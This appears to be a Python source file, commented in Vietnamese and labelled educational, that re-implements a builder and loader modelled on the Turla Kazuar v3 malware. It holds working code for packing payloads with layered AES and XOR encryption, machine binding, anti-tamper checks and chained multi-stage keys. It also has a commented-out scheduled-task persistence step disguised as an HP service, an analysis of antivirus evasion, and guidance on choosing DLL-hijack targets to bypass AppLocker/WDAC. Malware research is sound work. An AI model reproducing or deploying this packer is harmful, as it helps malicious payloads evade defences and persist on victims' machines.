# --- Buoc 4: Persistence (optional) ---
# Tao scheduled task hoac registry key de tu dong chay
# Uncomment neu can:
#
# $action = New-ScheduledTaskAction -Execute (Join-Path $deployDir "legitimate_app.exe")
# $trigger = New-ScheduledTaskTrigger -AtLogon
# Register-ScheduledTask -Action $action -Trigger $trigger -TaskName "HPPrinterService"
# Write-Host "[+] Persistence: Scheduled task created"
"""

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(script)


def _generate_loader_script(output_path: str, seed: str,
                            native_xor: bool, k1: int, k2: int, k3: int,
                            entry_class: str, entry_method: str,
                            machine_binding: bool):
    """
    Generate Python loader script — doc payload.enc va decrypt + chay.
    Day la loader thuc su chay duoc, mo phong flow Kazuar v3 Stage 1.
    """
    script = f'''#!/usr/bin/env python3
"""
Kazuar v3 Loader — Stage 1 Re-implementation
Generated by Kazuar v3 Builder

Mo phong day du flow cua .NET Loader (Stage 1):
  1. Doc payload.enc
  2. Parse header (magic, flags, size, integrity hash)
  3. (Optional) Remove native XOR layer
  4. AES-256-CBC decrypt (Key = SHA256(seed), IV = MD5(seed))
  5. Raw Inflate (decompress)
  6. "Load" payload (ghi ra file hoac execute)

Su dung:
  python loader.py                    # Decrypt payload.enc -> payload.dec
  python loader.py -i custom.enc      # Decrypt file khac
  python loader.py --verify           # Chi verify, khong ghi output
"""

import hashlib
import os
import struct
import sys
import zlib
import threading

SEED = "{seed}"
MACHINE_BINDING = {machine_binding}
NATIVE_XOR = {native_xor}
XOR_K1, XOR_K2, XOR_K3 = {k1}, {k2}, {k3}
ENTRY_CLASS = "{entry_class}"
ENTRY_METHOD = "{entry_method}"

MAGIC = b"KZ3B"
HEADER_SIZE = 45  # 4 + 2 + 4 + 32 + 3


def _xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def _pkcs7_unpad(data):
    pad_len = data[-1]
    return data[:-pad_len]


def native_xor_three_key(data, key1, key2, key3):
    result = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in data:
        result.append(byte ^ ((k1 + k2 ^ k3) & 0xFF))
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(result)


def get_machine_id():
    import platform
    from getpass import getuser
    parts = []
    try: parts.append(platform.node())
    except: pass
    try: parts.append(getuser())
    except: pass
    try: parts.append(os.environ.get("USERDOMAIN", ""))
    except: pass
    return "".join(parts)


def aes_cbc_decrypt(ciphertext, key, iv):
    try:
        from Crypto.Cipher import AES
        return _pkcs7_unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass
    result, prev = b"", iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i+16]
        result += _xor_bytes(_xor_bytes(block, key[:16]), prev)
        prev = block
    return _pkcs7_unpad(result)


def load_and_decrypt(input_path, verify_only=False):
    """Main loader flow — giong Kazuar v3 Stage 1."""

    # --- Buoc 1: Doc file ---
    with open(input_path, "rb") as f:
        data = f.read()
    print(f"[*] Loaded: {{input_path}} ({{len(data)}} bytes)")

    # --- Buoc 2: Xac dinh seed ---
    effective_seed = SEED
    if MACHINE_BINDING:
        effective_seed = get_machine_id() + SEED
        print(f"[*] Machine binding: seed = machine_id + base_seed")

    # --- Buoc 3: De-XOR header (neu can) ---
    xor_key = hashlib.sha256(effective_seed.encode()).digest()
    if data[:4] != MAGIC:
        test = _xor_bytes(data[:4], xor_key[:4])
        if test == MAGIC:
            header = bytearray(data[:HEADER_SIZE])
            for i in range(HEADER_SIZE):
                header[i] ^= xor_key[i % len(xor_key)]
            data = bytes(header) + data[HEADER_SIZE:]
            print("[+] Header de-XOR: OK")
        else:
            print("[!] Invalid file format")
            sys.exit(1)

    # --- Buoc 4: Parse header ---
    flags = struct.unpack_from("<H", data, 4)[0]
    original_size = struct.unpack_from("<I", data, 6)[0]
    stored_hash = data[10:42]
    xor_k1, xor_k2, xor_k3 = struct.unpack_from("<BBB", data, 42)
    encrypted = data[HEADER_SIZE:]

    print(f"[*] Original size: {{original_size}} bytes")
    print(f"[*] Encrypted size: {{len(encrypted)}} bytes")

    # --- Buoc 5: Anti-tamper check ---
    if flags & 0x02:
        actual_hash = hashlib.sha256(encrypted).digest()
        if actual_hash != stored_hash:
            print("[!] INTEGRITY CHECK FAILED — file has been tampered!")
            sys.exit(1)
        print("[+] Integrity check: PASSED")

    # --- Buoc 6: Remove native XOR layer ---
    if flags & 0x10:
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        print(f"[+] Native XOR removed: keys=({{xor_k1}}, {{xor_k2}}, {{xor_k3}})")

    # --- Buoc 7: AES-256-CBC decrypt ---
    aes_key = hashlib.sha256(effective_seed.encode()).digest()
    aes_iv = hashlib.md5(effective_seed.encode()).digest()
    decrypted_compressed = aes_cbc_decrypt(encrypted, aes_key, aes_iv)
    print("[+] AES-256-CBC decrypt: OK")

    # --- Buoc 8: Raw Inflate (decompress) ---
    decrypted = zlib.decompress(decrypted_compressed, -15)
    print(f"[+] Decompressed: {{len(decrypted)}} bytes")

    if len(decrypted) != original_size:
        print(f"[!] Size mismatch: expected {{original_size}}, got {{len(decrypted)}}")

    if verify_only:
        print("[+] Verification complete — payload is valid")
        return decrypted

    # --- Buoc 9: "Load" payload ---
    output_path = input_path.replace(".enc", ".dec")
    if output_path == input_path:
        output_path = input_path + ".dec"
    with open(output_path, "wb") as f:
        f.write(decrypted)
    print(f"[+] Payload written: {{output_path}}")

    # --- Buoc 10: Simulate thread execution (giong Kazuar v3) ---
    print(f"[*] Entry point: {{ENTRY_CLASS}}.{{ENTRY_METHOD}}()")
    print(f"[*] Simulating: CreateThread -> entry point")

    def _thread_target():
        print(f"    [Thread] Payload loaded ({{len(decrypted)}} bytes)")
        print(f"    [Thread] Would call: {{ENTRY_CLASS}}.{{ENTRY_METHOD}}()")
        # Trong thuc te: Assembly.Load(decrypted) -> GetType -> GetMethod -> Invoke

    t = threading.Thread(target=_thread_target, daemon=True)
    t.start()
    t.join(timeout=5)
    print("[+] Thread execution: complete")

    return decrypted


if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Kazuar v3 Loader — Stage 1")
    parser.add_argument("-i", "--input", default="payload.enc")
    parser.add_argument("--verify", action="store_true")
    args = parser.parse_args()
    load_and_decrypt(args.input, args.verify)
'''

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(script)


def extract_payload(packed_data: bytes, seed: str,
                    machine_binding: bool = False,
                    verbose: bool = True) -> bytes:
    """
    Extract payload tu packed data.

    Flow nguoc lai voi build:
      1. De-XOR header (neu can)
      2. Doc flags va metadata
      3. Kiem tra integrity
      4. De-XOR native layer (neu co)
      5. AES decrypt + decompress
    """
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    # --- Buoc 1: De-XOR header ---
    xor_key = derive_key(effective_seed)
    if packed_data[:4] != MAGIC and _xor_bytes(packed_data[:4], xor_key[:4]) == MAGIC:
        header = bytearray(packed_data[:HEADER_SIZE])
        for i in range(HEADER_SIZE):
            header[i] ^= xor_key[i % len(xor_key)]
        if header[:4] != MAGIC:
            raise ValueError("Invalid format hoac sai seed/machine")
        packed_data = bytes(header) + packed_data[HEADER_SIZE:]
        if verbose:
            print("  [+] Header de-XOR thanh cong")
    elif packed_data[:4] != MAGIC:
        raise ValueError("Invalid format hoac sai seed/machine")

    # --- Buoc 2: Doc header ---
    flags = struct.unpack("<H", packed_data[4:6])[0]
    original_size = struct.unpack("<I", packed_data[6:10])[0]
    stored_hash = packed_data[10:42]
    xor_k1, xor_k2, xor_k3 = struct.unpack("<BBB", packed_data[42:45])
    encrypted = packed_data[HEADER_SIZE:]

    if verbose:
        active_flags = []
        if flags & FLAG_XOR_OBFUSCATION:   active_flags.append("xor_obf")
        if flags & FLAG_ANTI_TAMPER:       active_flags.append("anti_tamper")
        if flags & FLAG_MACHINE_BINDING:   active_flags.append("machine_bind")
        if flags & FLAG_STRING_OBFUSCATION: active_flags.append("string_obf")
        if flags & FLAG_NATIVE_XOR:        active_flags.append("native_xor")
        if flags & FLAG_DLL_SIDELOADING:   active_flags.append("dll_sideload")
        if flags & FLAG_COM_ABUSE:         active_flags.append("com_abuse")
        if flags & FLAG_THREAD_EXECUTION:  active_flags.append("thread_exec")
        print(f"  [+] Flags: {', '.join(active_flags) if active_flags else 'none'}")
        print(f"  [+] Original size: {original_size} bytes")

    # --- Buoc 3: Anti-tamper check ---
    if flags & FLAG_ANTI_TAMPER:
        if compute_integrity_hash(encrypted) != stored_hash:
            raise ValueError("Integrity check FAILED — file bi tampered")
        if verbose:
            print("  [+] Integrity check: PASSED")

    if (flags & FLAG_MACHINE_BINDING) and not machine_binding:
        print("  [!] Payload nay can machine_binding — chay tren dung may goc.")

    # --- Buoc 4: De-XOR native layer ---
    if flags & FLAG_NATIVE_XOR:
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        if verbose:
            print(f"  [+] Native XOR removed: keys=({xor_k1}, {xor_k2}, {xor_k3})")

    # --- Buoc 5: AES decrypt + decompress ---
    decrypted = decrypt_payload(encrypted, effective_seed)
    if len(decrypted) != original_size:
        print(f"  [!] Size mismatch: expected {original_size}, got {len(decrypted)}")
    return decrypted


# ============================================================================
# PHAN 8: REPORT — BAO CAO FLOW HOAT DONG
# ============================================================================

def print_report():
    """In bao cao chi tiet flow hoat dong cua Kazuar v3 va cac tinh nang evasion."""
    report = """
================================================================================
       KAZUAR V3 LOADER — BAO CAO FLOW HOAT DONG & PHAN TICH EVASION
================================================================================
       Nguon: Dominik Reichel (r136a1.dev) — "Command and Evade"
       POC:   github.com/TheEnergyStory/
================================================================================

1. TONG QUAN FLOW HOAT DONG
----------------------------

Kazuar v3 Loader hoat dong theo kien truc 3 stage:

  [Stage 0: Native Loader]
       |
       | DLL Sideloading: hpbprndiLOC.dll duoc load boi HP application
       | XOR Decrypt: Three-key running XOR de giai ma Stage 1
       |
       v
  [Stage 1: .NET Loader]
       |
       | AES-256-CBC Decrypt: Key = SHA256(seed), IV = MD5(seed)
       | Raw Inflate: Decompress payload
       | Reflection: Load assembly + tim entry point
       |
       v
  [Stage 2: .NET Payload (Kazuar Backdoor)]
       |
       | Chay tren thread rieng
       | Ket noi C2 server
       |
       v
  [Backdoor Active]


2. CHI TIET TUNG STAGE
-----------------------

STAGE 0 — Native Loader (hpbprndiLOC.dll):
  - Duoc load qua DLL Sideloading (HP FutureSmart application)
  - Dung XOR three-key running de giai ma Stage 1
  - Treo tat ca thread cua process truoc khi chay payload
  - Goi LoadLibrary voi control flow redirection

STAGE 1 — .NET Loader:
  - Nhan: encrypted payload (byte[]) + seed (string) + 3 flags (bool)
  - Quy trinh:
    1. Thu thap machine info (hostname/username/domain) theo flags
    2. Ghep machine info + base seed -> effective seed
    3. Key = SHA256(effective_seed), IV = MD5(effective_seed)
    4. AES-256-CBC decrypt -> PKCS7/ISO10126 unpad -> Raw Inflate
    5. Assembly.Load(decrypted_bytes) -> load .NET DLL vao memory
    6. Tim entry class (thu 3 ten ung vien -> forward compatibility)
    7. Tao thread moi -> goi entry method

STAGE 2 — Kazuar Backdoor:
  - Backdoor chinh cua Turla group
  - Chay tren thread rieng, tach khoi main process
  - Ket noi C2, nhan lenh, thuc thi


3. PHAN TICH TUNG TINH NANG EVASION
-------------------------------------

[E1] XOR String Obfuscation
  Ky thuat goc:  CorrypanEncalle -> OpanduplldGessegeq -> GenermprveVennoli
  Y nghia:       Moi ten API .NET bi ma hoa thanh mang int[]. Chi giai ma
                 tai runtime khi can goi API do.
  Hieu qua:      AV static scan khong thay "SHA256", "AES", "CryptoStream"
  Re-implement:  Builder ma hoa moi string nhay cam (URL, filename, key)
                 bang PRF + XOR. Output la mang int[] + length.
  Flag:          --string-obfuscation enable/disable

[E2] MVID Anti-Tamper
  Ky thuat goc:  OpanduplldGessegeq dung StackFrame(2) lay MVID
  Y nghia:       MVID (Module Version ID) la GUID duy nhat cua file DLL.
                 Neu ai sua 1 byte -> MVID doi -> XOR key doi -> crash.
  Hieu qua:      Chong patch: analyst khong the sua code roi chay lai
  Re-implement:  SHA256 hash cua encrypted data, luu trong header.
                 Extract se tinh lai va so sanh truoc khi decrypt.
  Flag:          --anti-tamper enable/disable

[E3] Machine Binding
  Ky thuat goc:  3 bool flags trong EeseOleAscaUtcent
  Y nghia:       seed = hostname + username + domain + base_seed
                 -> payload chi decrypt duoc tren dung may goc
  Hieu qua:      Analyst lay duoc payload nhung khong biet seed day du
                 -> khong decrypt duoc tren may cua ho
  Re-implement:  get_machine_id() + base_seed -> derive_key/derive_iv
  Flag:          --machine-binding enable/disable

[E4] DLL Sideloading
  Ky thuat goc:  HP FutureSmart EXE load hpbprndiLOC.dll
  Y nghia:       Chay code qua EXE hop phap co chu ky so. AV thay HP
                 application chay -> trust -> khong scan ky.
  Hieu qua:      Bypass application whitelisting (AppLocker, WDAC)
  Dieu kien:     EXE load DLL bang ten (khong full path),
                 DLL khong nam trong KnownDLLs,
                 Proxy DLL export dung functions
  Re-implement:  Builder tao metadata mo ta DLL target + functions
  Flag:          --dll-sideloading enable/disable

[E5] COM Shell Abuse
  Ky thuat goc:  ShellWindowComFolderCreate POC
  Y nghia:       Tao folder qua COM IShellDispatch -> explorer.exe la
                 process thuc hien -> hanh vi "hop phap" tu goc nhin AV
  Hieu qua:      Tranh bi hook CreateDirectory/CreateFile boi AV
  Re-implement:  Builder tao metadata mo ta COM abuse flow
  Flag:          --com-abuse enable/disable

[E6] Native XOR Layer
  Ky thuat goc:  Three-key running XOR trong hpbprndiLOC.dll
  Y nghia:       Boc AES ciphertext bang 1 lop XOR -> thay doi entropy
                 profile cua file. AV khong nhan dien do la ciphertext.
  Hieu qua:      Lam cham static analysis, an cau truc that cua data
  Re-implement:  native_xor_three_key() boc ngoai AES output
  Flag:          --native-xor enable/disable

[E7] Thread Execution
  Ky thuat goc:  CreateThread trong EeseOleAscaUtcent
  Y nghia:       Payload chay tren thread rieng, debugger phai attach
                 dung thread moi thay duoc. Main thread van hoat dong
                 binh thuong.
  Hieu qua:      Anti-debug + fault isolation
  Re-implement:  Metadata chi dinh entry class + method + thread config
  Flag:          --thread-execution enable/disable

[E8] Reflection-based API Calls
  Ky thuat goc:  VegeAtjovePprongpe wrapper class
  Y nghia:       Moi API .NET duoc goi gian tiep qua Reflection:
                 Type.GetType(ten) -> CreateInstance -> Invoke
                 AV khong thay direct call den API nhay cam.
  Hieu qua:      Tranh static detection cua AV signature-based
  Lien quan:     Ho tro cho E1 (XOR String Obfuscation)
                 Ten API bi XOR -> giai ma -> goi qua Reflection


4. BUILDER SCRIPT — CACH SU DUNG
----------------------------------

  # Mac dinh (chi AES encrypt):
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"

  # Bat tat ca evasion:
  python kazuar_builder.py -i payload.bin -o packed.bin --evasion enable

  # Bat tung flag rieng le:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "myseed" \\
      --anti-tamper enable \\
      --machine-binding enable \\
      --native-xor enable \\
      --string-obfuscation enable

  # Giai ma:
  python kazuar_builder.py -i packed.bin -o unpacked.bin --seed "myseed" -m decrypt

  # Xem report nay:
  python kazuar_builder.py --report


5. MAPPING CODE
----------------

  C# Class (obfuscated)      | Chuc nang               | Python function
  ---------------------------+-------------------------+------------------------
  SetelpSvonseluee           | PRF constants           | GLOBAL_KEY, C1, C2, C3
  GenermprveVennoli           | PRF keystream           | prf_keystream()
  OpanduplldGessegeq          | XOR decrypt string      | xor_decrypt_string()
  CorrypanEncalle              | XOR encrypt wrapper     | xor_encrypt_string()
  WingmitDiokonem             | SHA256 -> Key           | derive_key()
  StcmbecconRssbjecti         | MD5 -> IV               | derive_iv()
  SertyRetsSiss               | AES setup               | aes_cbc_encrypt/decrypt()
  GaldpadngiPoro              | Encrypt pipeline        | encrypt_payload()
  EeseOleAscaUtcent           | Entry point + evasion   | build_payload()
  hpbprndiLOC.dll (native)   | XOR layer               | native_xor_three_key()

================================================================================
"""
    print(report)


# ============================================================================
# PHAN 9: CLI
# ============================================================================

def main():
    parser = argparse.ArgumentParser(
        description="Kazuar v3 Builder — Educational Re-implementation (Yeu cau 2)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""Vi du:
  python kazuar_builder.py -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py -i payload.bin -o packed.bin --evasion enable
  python kazuar_builder.py -i packed.bin -o unpacked.bin -m decrypt --seed "2337973361"
  python kazuar_builder.py --report"""
    )

    parser.add_argument("-i", "--input", type=str)
    parser.add_argument("-o", "--output", type=str)
    parser.add_argument("-s", "--seed", type=str, default="2337973361")
    parser.add_argument("-m", "--mode", choices=["encrypt", "decrypt"], default="encrypt")

    parser.add_argument("--evasion", choices=["enable", "disable"],
                        help="Bat/tat TAT CA evasion features")

    parser.add_argument("--xor-obfuscation", choices=["enable", "disable"], default="disable",
                        help="XOR obfuscate header (che giau magic bytes)")
    parser.add_argument("--anti-tamper", choices=["enable", "disable"], default="disable",
                        help="SHA256 integrity check (chong sua doi file)")
    parser.add_argument("--machine-binding", choices=["enable", "disable"], default="disable",
                        help="Ghep machine info vao seed (chi decrypt tren may goc)")
    parser.add_argument("--string-obfuscation", choices=["enable", "disable"], default="disable",
                        help="XOR encrypt ten API (giong CorrypanEncalle)")
    parser.add_argument("--native-xor", choices=["enable", "disable"], default="disable",
                        help="Them lop XOR boc ngoai AES (giong hpbprndiLOC.dll)")
    parser.add_argument("--dll-sideloading", choices=["enable", "disable"], default="disable",
                        help="Tao metadata DLL sideloading")
    parser.add_argument("--com-abuse", choices=["enable", "disable"], default="disable",
                        help="Tao metadata COM Shell folder abuse")
    parser.add_argument("--thread-execution", choices=["enable", "disable"], default="disable",
                        help="Danh dau payload chay tren thread rieng")

    parser.add_argument("--report", action="store_true",
                        help="In bao cao chi tiet flow Kazuar v3 + evasion analysis")

    args = parser.parse_args()

    if args.report:
        print_report()
        return

    if not args.input or not args.output:
        parser.error("-i/--input va -o/--output la bat buoc (tru khi dung --report)")

    # Parse flags
    xor_obf = args.xor_obfuscation == "enable"
    anti_tamp = args.anti_tamper == "enable"
    machine_bind = args.machine_binding == "enable"
    string_obf = args.string_obfuscation == "enable"
    native_xor = args.native_xor == "enable"
    dll_sideload = args.dll_sideloading == "enable"
    com_abuse = args.com_abuse == "enable"
    thread_exec = args.thread_execution == "enable"

    if args.evasion:
        flag = args.evasion == "enable"
        xor_obf = anti_tamp = machine_bind = flag
        string_obf = native_xor = flag
        dll_sideload = com_abuse = thread_exec = flag

    if not os.path.isfile(args.input):
        print(f"[!] Khong tim thay: {args.input}")
        sys.exit(1)

    with open(args.input, "rb") as f:
        input_data = f.read()

    # In thong tin
    print(f"[*] Mode: {args.mode}")
    print(f"[*] Input: {args.input} ({len(input_data)} bytes)")
    print(f"[*] Seed: \"{args.seed}\"")
    print(f"[*] Evasion flags:")
    print(f"      xor_obfuscation:   {'ON' if xor_obf else 'OFF'}")
    print(f"      anti_tamper:       {'ON' if anti_tamp else 'OFF'}")
    print(f"      machine_binding:   {'ON' if machine_bind else 'OFF'}")
    print(f"      string_obfuscation:{'ON' if string_obf else 'OFF'}")
    print(f"      native_xor:        {'ON' if native_xor else 'OFF'}")
    print(f"      dll_sideloading:   {'ON' if dll_sideload else 'OFF'}")
    print(f"      com_abuse:         {'ON' if com_abuse else 'OFF'}")
    print(f"      thread_execution:  {'ON' if thread_exec else 'OFF'}")
    print()

    if args.mode == "encrypt":
        output_data, metadata = build_payload(
            input_data, args.seed,
            xor_obfuscation=xor_obf,
            anti_tamper=anti_tamp,
            machine_binding=machine_bind,
            string_obfuscation=string_obf,
            native_xor=native_xor,
            dll_sideloading=dll_sideload,
            com_abuse=com_abuse,
            thread_execution=thread_exec,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        # Luu metadata
        meta_path = args.output + ".meta.json"
        with open(meta_path, "w", encoding="utf-8") as f:
            json.dump(metadata, f, indent=2, ensure_ascii=False)

        ratio = len(output_data) / len(input_data) * 100 if input_data else 0
        print(f"\n[+] Encrypted: {len(input_data)} -> {len(output_data)} bytes ({ratio:.1f}%)")
        print(f"[+] Saved: {args.output}")
        print(f"[+] Metadata: {meta_path}")

    else:
        output_data = extract_payload(
            input_data, args.seed,
            machine_binding=machine_bind,
        )

        with open(args.output, "wb") as f:
            f.write(output_data)

        print(f"\n[+] Decrypted: {len(input_data)} -> {len(output_data)} bytes")
        print(f"[+] Saved: {args.output}")


# ============================================================================
# PHAN 10: TRIEN KHAI THEO GOP Y POC
# ============================================================================
# Gop y tu mentor/reviewer:
#   1. Encrypt payload voi random key (thay vi seed co dinh) -> Gen key moi
#   2. Cac stage .NET -> re-implement (builder nhan input la cac stage)
#   3. DLL Hijack: Neu input la EXE khac thi duoc khong? Dieu kien?

# --------------------------------------------------------------------------
# 10a. ENCRYPT VOI RANDOM KEY PER STAGE
# --------------------------------------------------------------------------
# Thay vi dung seed co dinh (SHA256(seed) -> key), sinh key random cho moi
# stage. Dieu nay tang bao mat vi:
#   - Moi stage co key rieng, compromise 1 stage khong anh huong stage khac
#   - Khong the brute-force seed de giai ma tat ca
#   - Van dung chung thuat toan (AES-256-CBC) nen code thay doi it

def gen_random_key() -> bytes:
    """Sinh AES-256 key random (32 bytes) thay vi derive tu seed."""
    return os.urandom(32)


def gen_random_iv() -> bytes:
    """Sinh AES IV random (16 bytes) thay vi derive tu seed."""
    return os.urandom(16)


def encrypt_stage_random_key(plaintext: bytes,
                             compress: bool = True) -> tuple[bytes, bytes, bytes]:
    """
    Encrypt 1 stage voi random key/iv (thay vi seed co dinh).

    Giong pipeline cua Kazuar v3 (Deflate + AES-256-CBC) nhung key la random.
    Returns: (ciphertext, key, iv) — key/iv can duoc luu de decrypt.
    """
    key = gen_random_key()
    iv = gen_random_iv()

    if compress:
        data = zlib.compress(plaintext, level=9)[2:-4]
    else:
        data = plaintext

    encrypted = aes_cbc_encrypt(data, key, iv)
    return encrypted, key, iv


def decrypt_stage_random_key(ciphertext: bytes, key: bytes, iv: bytes,
                             compressed: bool = True) -> bytes:
    """Decrypt stage da encrypt voi random key."""
    decrypted = aes_cbc_decrypt(ciphertext, key, iv)
    if compressed:
        decrypted = zlib.decompress(decrypted, -15)
    return decrypted


# --------------------------------------------------------------------------
# 10b. MULTI-STAGE BUILDER
# --------------------------------------------------------------------------
# Kazuar v3 co 3 stage:
#   Stage 0: Native loader (hpbprndiLOC.dll)
#   Stage 1: .NET loader (decrypt + load Stage 2)
#   Stage 2: .NET payload (Kazuar backdoor)
#
# Builder nay cho phep dong goi nhieu stage, moi stage co key rieng.
# 2 che do:
#   - independent: moi stage encrypt rieng, key luu trong manifest
#   - chained: key cua stage N+1 duoc nhung vao stage N
#              -> chi can key cua stage 0 de unlock toan bo

STAGE_MAGIC = b"KZ3S"


def build_multistage_independent(stage_files: list[str],
                                 output_dir: str) -> dict:
    """
    Encrypt nhieu stage doc lap, moi stage key random rieng.
    Key duoc luu vao manifest.json.

    Giong cach Kazuar v3 luu tru nhung voi random key thay vi seed.
    """
    os.makedirs(output_dir, exist_ok=True)
    manifest = {"version": 1, "mode": "independent", "stages": []}

    for i, stage_file in enumerate(stage_files):
        with open(stage_file, "rb") as f:
            plaintext = f.read()

        encrypted, key, iv = encrypt_stage_random_key(plaintext)

        stage_name = f"stage_{i}.enc"
        stage_path = os.path.join(output_dir, stage_name)
        with open(stage_path, "wb") as f:
            f.write(encrypted)

        manifest["stages"].append({
            "index": i,
            "original_name": os.path.basename(stage_file),
            "original_size": len(plaintext),
            "encrypted_file": stage_name,
            "key": key.hex(),
            "iv": iv.hex(),
            "sha256": hashlib.sha256(plaintext).hexdigest(),
        })

        print(f"  [+] Stage {i}: {os.path.basename(stage_file)} "
              f"({len(plaintext)} -> {len(encrypted)} bytes)")
        print(f"      Key: {key.hex()[:16]}...")
        print(f"      IV:  {iv.hex()}")

    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    print(f"\n  [+] Manifest saved: {manifest_path}")
    return manifest


def build_multistage_chained(stage_files: list[str],
                             output_dir: str) -> dict:
    """
    Encrypt stages theo chuoi (chain):
      - Stage N chua key de decrypt stage N+1
      - Chi can key cua stage 0 de unlock toan bo

    Giong cach Kazuar v3 loader hoat dong:
      Stage 0 (native) decrypt Stage 1 (.NET)
      -> Stage 1 decrypt Stage 2 (payload)
    """
    os.makedirs(output_dir, exist_ok=True)
    stages_data = []

    for stage_file in stage_files:
        with open(stage_file, "rb") as f:
            stages_data.append(f.read())

    keys = [gen_random_key() for _ in stages_data]
    ivs = [gen_random_iv() for _ in stages_data]

    # Encrypt tu stage cuoi -> stage dau
    for i in range(len(stages_data) - 1, -1, -1):
        payload = stages_data[i]

        if i < len(stages_data) - 1:
            # Nhung key+iv cua stage tiep theo vao cuoi payload hien tai
            next_key_iv = keys[i + 1] + ivs[i + 1]  # 48 bytes
            payload = payload + struct.pack("<I", len(stages_data[i])) + next_key_iv

        compressed = zlib.compress(payload, level=9)[2:-4]
        encrypted = aes_cbc_encrypt(compressed, keys[i], ivs[i])

        stage_name = f"stage_{i}.enc"
        stage_path = os.path.join(output_dir, stage_name)
        with open(stage_path, "wb") as f:
            f.write(encrypted)

        print(f"  [+] Stage {i}: {os.path.basename(stage_files[i])} "
              f"({len(stages_data[i])} bytes) -> chained")

    manifest = {
        "version": 1,
        "mode": "chained",
        "entry_key": keys[0].hex(),
        "entry_iv": ivs[0].hex(),
        "stages": [
            {"index": i, "original_name": os.path.basename(stage_files[i]),
             "encrypted_file": f"stage_{i}.enc"}
            for i in range(len(stages_data))
        ]
    }

    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, "w") as f:
        json.dump(manifest, f, indent=2)

    print(f"\n  [+] Chain encrypted. Entry key: {keys[0].hex()[:16]}...")
    print(f"  [+] Manifest saved: {manifest_path}")
    return manifest


def extract_multistage(input_dir: str, output_dir: str) -> None:
    """Decrypt tat ca stages tu manifest."""
    manifest_path = os.path.join(input_dir, "manifest.json")
    with open(manifest_path, "r") as f:
        manifest = json.load(f)

    os.makedirs(output_dir, exist_ok=True)

    if manifest["mode"] == "independent":
        for stage_info in manifest["stages"]:
            stage_path = os.path.join(input_dir, stage_info["encrypted_file"])
            with open(stage_path, "rb") as f:
                stage_data = f.read()

            key = bytes.fromhex(stage_info["key"])
            iv = bytes.fromhex(stage_info["iv"])
            decrypted = decrypt_stage_random_key(stage_data, key, iv)

            actual_hash = hashlib.sha256(decrypted).hexdigest()
            status = "OK" if actual_hash == stage_info["sha256"] else "FAILED"
            print(f"  [+] Stage {stage_info['index']}: integrity {status}")

            out_path = os.path.join(output_dir, stage_info["original_name"])
            with open(out_path, "wb") as f:
                f.write(decrypted)

    elif manifest["mode"] == "chained":
        key = bytes.fromhex(manifest["entry_key"])
        iv = bytes.fromhex(manifest["entry_iv"])

        for i, stage_info in enumerate(manifest["stages"]):
            stage_path = os.path.join(input_dir, stage_info["encrypted_file"])
            with open(stage_path, "rb") as f:
                stage_data = f.read()

            decrypted = decrypt_stage_random_key(stage_data, key, iv)

            if i < len(manifest["stages"]) - 1:
                original_size = struct.unpack("<I", decrypted[-(48 + 4):-48])[0]
                next_key_iv = decrypted[-48:]
                key = next_key_iv[:32]
                iv = next_key_iv[32:]
                decrypted = decrypted[:original_size]

            out_path = os.path.join(output_dir, stage_info["original_name"])
            with open(out_path, "wb") as f:
                f.write(decrypted)
            print(f"  [+] Stage {i}: decrypted -> {out_path} ({len(decrypted)} bytes)")


# --------------------------------------------------------------------------
# 10c. DLL HIJACK CHO EXE — PHAN TICH DIEU KIEN
# --------------------------------------------------------------------------
# Kazuar v3 dung DLL Sideloading qua HP application.
# Cau hoi: Neu input la EXE khac (khong phai HP) thi duoc khong?
#
# DAP AN: CO, nhung can thoa cac dieu kien:
#
# 1. EXE phai load DLL bang ten (khong full path)
#    LoadLibrary("target.dll")           -> hijack duoc
#    LoadLibrary("C:\\...\\target.dll")   -> KHONG hijack duoc
#
# 2. DLL khong nam trong KnownDLLs
#    kernel32.dll, ntdll.dll, user32.dll  -> KHONG hijack duoc (cached boi SMSS)
#    version.dll, dbghelp.dll, winmm.dll  -> hijack duoc
#
# 3. EXE nen co chu ky so hop le
#    -> Bypass AppLocker / WDAC
#    -> Tang trust level
#    -> Unsigned van chay nhung de bi phat hien
#
# 4. Proxy DLL phai export dung cac function EXE can
#    -> Forward calls sang DLL goc (DLL proxying)
#
# 5. EXE khong duoc dung bao ve:
#    -> SetDefaultDllDirectories()
#    -> LOAD_LIBRARY_SEARCH_SYSTEM32 flag
#    -> Manifest voi <dependentAssembly> redirect

KNOWN_DLLS = {
    "kernel32.dll", "kernelbase.dll", "ntdll.dll",
    "advapi32.dll", "clbcatq.dll", "combase.dll",
    "comdlg32.dll", "coml2.dll", "difxapi.dll",
    "gdi32.dll", "gdiplus.dll", "imagehlp.dll",
    "imm32.dll", "msctf.dll", "msvcrt.dll",
    "normaliz.dll", "nsi.dll", "ole32.dll",
    "oleaut32.dll", "psapi.dll", "rpcrt4.dll",
    "sechost.dll", "setupapi.dll", "shell32.dll",
    "shcore.dll", "shlwapi.dll", "user32.dll",
